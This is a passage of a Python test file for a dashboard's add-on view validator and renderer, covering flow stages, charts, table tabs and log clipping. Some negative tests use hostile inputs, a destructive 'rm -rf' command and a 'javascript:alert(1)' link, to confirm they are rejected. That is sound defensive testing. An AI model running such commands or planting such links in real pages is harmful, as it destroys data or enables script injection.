    for mutate in (
        lambda b: b["groups"][0]["items"][0].update(id="Bad Id"),
        lambda b: b["groups"][0]["items"][0]["panel"].update(command="rm -rf"),
        lambda b: b["groups"][0]["items"][0]["state"].update(tone="purple"),
        lambda b: b.update(param="svc=1"),
    ):
        bad = json.loads(json.dumps(good))
        mutate(bad["blocks"][0])
        assert check_view(bad) is None


# -- charts, a flow and table tabs (ORCH-746, the Pull requests page) ------------------------------------------
def _visual():
    folder = Path(__file__).resolve().parents[3] / "contracts" / "examples" / "addon-view"
    return json.loads((folder / "valid-pull-requests-visual.json").read_text())


def _rows(tree):
    return [x for x in walk(tree) if x["tag"] == "tr" and x["kids"] and x["kids"][0]["tag"] == "td"]


@node
def test_a_flow_draws_its_stages_with_linked_chips_progress_and_bars(tmp_path):
    tree = run(tmp_path, _visual())
    (flow,) = [x for x in walk(tree) if "blk-flow" in x["cls"]]
    stages = [x for x in walk(flow) if x["cls"].startswith("flow-stage") and x["cls"] != "flow-stages"]
    assert [x["cls"] for x in stages] == ["flow-stage active", "flow-stage", "flow-stage"]
    t = texts(flow)
    assert "Being checked" in t and "Group of 2" in t and "2 waiting" in t and "+3" in t
    title = next(x for x in walk(flow) if x["cls"] == "flow-title")
    assert title["attrs"]["href"] == "https://github.com/acme/app/pulls"
    chips = [x for x in walk(flow) if "flow-chip" in x["cls"] and x["tag"] == "a"]
    assert chips[0]["attrs"] == {
        "href": "https://github.com/acme/app/pull/12",
        "target": "_blank",
        "rel": "noopener noreferrer",
    }
    assert "info" in chips[0]["cls"]  # a chip in the stage being checked
    assert "warning" in chips[2]["cls"] and texts(chips[2]).startswith("1st:")  # paused, its place in words
    (bar,) = [x for x in walk(flow) if x["tag"] == "progress"]
    assert bar["attrs"]["aria-label"] == "Checks running 7 of about 12 minutes"
    bars = [x for x in walk(flow) if x["cls"].startswith("flow-bar ")]
    assert [b["cls"] for b in bars] == ["flow-bar t-good", "flow-bar t-bad", "flow-bar t-warn"]
    assert bars[2]["style"]["height"] == "100.0%" and bars[1]["style"]["height"] == "33.3%"


@node
def test_a_stage_of_a_flow_has_a_button_below_its_words(tmp_path):
    """ORCH-6915: "Start it again" where the merge queue has stopped."""
    from orch_dashboard.views import check_view

    v = _visual()
    act = {"op": "addon.act", "args": {"verb": "start-queue", "target": "q_runner"}}
    stage = v["blocks"][0]["stages"][0]
    stage["button"] = {"label": "Start it again", "action": act}
    assert check_view(v) is not None
    (box, *_) = [x for x in walk(run(tmp_path, v)) if x["cls"].startswith("flow-stage active")]
    at = [k["cls"] for k in box["kids"]]
    assert at.index("btn outline sm") == at.index("flow-text") + 1
    assert texts(box["kids"][at.index("btn outline sm")]) == "Start it again"
    stage["button"]["command"] = "orch stop"
    assert check_view(v) is None


@node
def test_a_flow_never_links_anything_but_tickets_and_https(tmp_path):
    v = _visual()
    v["blocks"][0]["stages"][1]["items"][0]["link"] = "javascript:alert(1)"
    v["blocks"][0]["link"] = "http://example.com"
    tree = run(tmp_path, v)
    assert not [x for x in walk(tree) if x["attrs"].get("href", "").startswith(("javascript", "http:"))]


@node
def test_two_half_charts_sit_side_by_side_with_bars_a_legend_and_words(tmp_path):
    tree = run(tmp_path, _visual())
    (pair,) = [x for x in walk(tree) if x["cls"] == "blk-pair"]
    charts = [k for k in pair["kids"] if "blk-chart" in k["cls"]]
    assert len(charts) == 2
    cols = [x for x in walk(charts[0]) if x["cls"] == "chart-col"]
    assert len(cols) == 7 and cols[-1]["attrs"]["aria-label"] == "Today: Opened 1, Merged 0"
    assert cols[0]["attrs"]["role"] == "img"
    bars = [x for x in walk(cols[5]) if x["cls"].startswith("chart-bar ")]
    assert [(b["cls"], b["style"]["height"]) for b in bars] == [
        ("chart-bar c-neutral", "83.3%"),
        ("chart-bar c-good", "66.7%"),
    ]
    assert "Opened" in texts(charts[0]) and "Merged" in texts(charts[0])
    axis = next(x for x in walk(charts[0]) if x["cls"] == "chart-axis")
    assert [k["text"] for k in axis["kids"]] == ["6", "3", "0"]
    stacked = next(x for x in walk(charts[1]) if x["cls"].startswith("chart-bars"))
    assert stacked["cls"] == "chart-bars stacked"


@node
def test_a_chart_with_nothing_shows_its_empty_state(tmp_path):
    v = _visual()
    for x in v["blocks"][1]["series"]:
        x["values"] = [0] * 7
    tree = run(tmp_path, v)
    chart = next(x for x in walk(tree) if "blk-chart" in x["cls"])
    assert "Nothing in the last week" in texts(chart) and not [
        x for x in walk(chart) if x["cls"] == "chart-col"
    ]


@node
def test_table_tabs_count_each_state_and_fold_shows_the_rest_on_a_click(tmp_path):
    v = _visual()
    tree = run(tmp_path, v)
    tabs = [x for x in walk(tree) if x["attrs"].get("role") == "tab"]
    assert [texts(t) for t in tabs] == ["All 3", "Checks failed 1", "In line 2"]
    assert tabs[0]["attrs"]["aria-selected"] == "true"
    assert [bool(r.get("hidden")) for r in _rows(tree)] == [False, False, True]  # fold 2
    assert "Show 1 more" in texts(tree)
    opened = run(tmp_path, v, click=["Show 1 more"])
    assert not [r for r in _rows(opened) if r.get("hidden")]
    picked = run(tmp_path, v, click=["In line"])
    assert [bool(r.get("hidden")) for r in _rows(picked)] == [True, False, False]
    assert "Show 1 more" not in texts(picked)  # a tab shows all of its rows


@node
def test_a_table_keeps_its_tab_when_the_page_is_painted_again(tmp_path):
    """The dashboard paints an add-on page again on every poll; the chosen tab and its rows stay (ORCH-746)."""
    v = _visual()
    again = run(tmp_path, v, click=["In line"], repaint=True)
    tabs = {texts(t): t["attrs"]["aria-selected"] for t in walk(again) if t["attrs"].get("role") == "tab"}
    assert tabs == {"All 3": "false", "Checks failed 1": "false", "In line 2": "true"}
    assert [bool(r.get("hidden")) for r in _rows(again)] == [True, False, False]
    assert [r["data"].get("f") for r in _rows(again)] == ["Checks failed", "In line", "In line"]


@node
def test_table_cells_link_on_their_own_and_a_tone_is_a_chip_with_its_word(tmp_path):
    tree = run(tmp_path, _visual())
    first = _rows(tree)[0]
    num, pr, ticket, state = first["kids"]
    assert (
        num["kids"][0]["cls"] == "cell-link"
        and pr["cls"] == "cell-main"
        and pr["kids"][0]["attrs"]["href"] == "#ticket/t_aaaaa1"
    )
    assert num["kids"][0]["attrs"]["href"] == "https://github.com/acme/app/pull/12"
    assert ticket["kids"][0]["cls"] == "cell-ref" and ticket["kids"][0]["attrs"]["href"] == "#ticket/t_aaaaa1"
    assert state["kids"][0]["cls"] == "chip danger" and state["kids"][0]["text"] == "Checks failed"
    table = next(x for x in walk(tree) if x["tag"] == "table")
    assert table["cls"] == "blk-table data-table compact"


def test_a_chart_series_needs_one_number_per_label():
    from orch_dashboard.views import check_view

    v = _visual()
    assert check_view(v) is not None
    v["blocks"][1]["series"][0]["values"] = [7]  # 7 labels, 1 number: refused, not drawn as zeros
    assert check_view(v) is None


def test_split_log_takes_as_many_lines_as_the_contract_and_no_more():
    """ORCH-639: the contract allowed 100 log lines, the dashboard still refused more than 20 ('Can't show Services')."""
    from orch_dashboard.views import check_view

    schema = json.loads(
        (Path(__file__).resolve().parents[3] / "contracts/addon-view.schema.json").read_text()
    )
    panel = schema["$defs"]["splitItem"]["properties"]["panel"]["properties"]
    most = panel["log"]["properties"]["lines"]["maxItems"]
    page = _services()
    page["blocks"][0]["groups"][0]["items"][0]["panel"]["log"]["lines"] = [f"line {i}" for i in range(most)]
    assert check_view(page) is not None
    page["blocks"][0]["groups"][0]["items"][0]["panel"]["log"]["lines"].append("one more")
    assert check_view(page) is None


def test_conversations_block_is_checked_by_the_view_contract():
    from orch_dashboard import views

    msg = {
        "id": "m_1",
        "who": "you",
        "at": "today 18:09",
        "text": "Hi",
        "state": {"label": "Not sent yet", "tone": "warn"},
    }
    conv = {
        "id": "ws_abcde12345",
        "name": "Sales",
        "messages": [msg],
        "offline": "Not sent yet: 1 message to Sales.",
    }
    base = {"schema": "orch.addon-view/1", "generated_at": "2026-11-25T10:00:00Z"}
    ok = views.check_view({**base, "blocks": [{"type": "conversations", "items": [conv]}]})
    assert ok and ok["blocks"][0]["items"][0]["messages"][0]["state"]["label"] == "Not sent yet"
    bad = {**conv, "messages": [{**msg, "text": "<b>x</b>"}]}
    assert views.check_view({**base, "blocks": [{"type": "conversations", "items": [bad]}]}) is None


def test_split_clips_a_long_log_line_without_losing_the_page():
    from orch_dashboard.views import check_view

    v = _services()
    v["blocks"][0]["groups"][0]["items"][0]["panel"]["log"]["lines"] = ["x" * 300]
    out = check_view(v)
    assert out is not None
    assert len(out["blocks"]) == len(v["blocks"])
    assert out["blocks"][0]["groups"][0]["items"][0]["panel"]["log"]["lines"] == ["x" * 199 + "…"]
